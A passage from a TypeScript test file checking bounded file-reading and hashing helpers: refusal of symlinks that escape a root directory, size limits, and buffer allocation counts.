      await mkdir(inside);
      await symlink(join(base, "f"), join(inside, "link"));
      expect(
        await hashBoundedFile(join(inside, "link"), 10, await realpath(inside)),
      ).toBeNull();
      expect(await hashBoundedFile(join(inside, "link"), 10)).toBe(
        sha("12345"),
      );
    }
  });

  test("readBoundedFile still returns the bytes, sized to the file", async () => {
    const data = Buffer.alloc(200 * 1024, 3);
    await writeFile(join(base, "r"), data);
    const got = await readBoundedFile(join(base, "r"), 10 * 1024 * 1024);
    expect(got?.equals(data)).toBe(true);
    expect(await readBoundedFile(join(base, "r"), data.length - 1)).toBeNull();
  });

  test("nit 1: hashes through one 1 MiB buffer, whatever the file size", async () => {
    const data = Buffer.alloc(5 * 1024 * 1024 + 1, 9);
    await writeFile(join(base, "big"), data);
    await writeFile(join(base, "small"), "abc");
    const alloc = vi.spyOn(Buffer, "alloc");
    try {
      expect(await hashBoundedFile(join(base, "big"), data.length)).toBe(
        sha(data),
      );
      // One chunk buffer: 1 MiB (16x fewer reads than 64 KiB), never the file.
      expect(alloc.mock.calls.map(([n]) => n)).toEqual([1024 * 1024]);
      alloc.mockClear();
      expect(await hashBoundedFile(join(base, "small"), 3)).toBe(sha("abc"));
      // A small file costs only its size + 1, not a whole chunk.
      expect(alloc.mock.calls.map(([n]) => n)).toEqual([4]);
    } finally {
      alloc.mockRestore();
    }
  });

  test("readBoundedFile holds one result buffer, never a grown copy", async () => {
    const data = Buffer.alloc(1024 * 1024 + 3, 5);
    await writeFile(join(base, "big"), data);
    const alloc = vi.spyOn(Buffer, "alloc");
    try {
      const got = await readBoundedFile(join(base, "big"), data.length);
      expect(got?.equals(data)).toBe(true);
      // The 64 KiB read buffer aside, one allocation: the result.
      expect(alloc.mock.calls.filter(([n]) => n > 64 * 1024)).toEqual([
        [data.length + 1],
      ]);
    } finally {
      alloc.mockRestore();
    }
  });
});
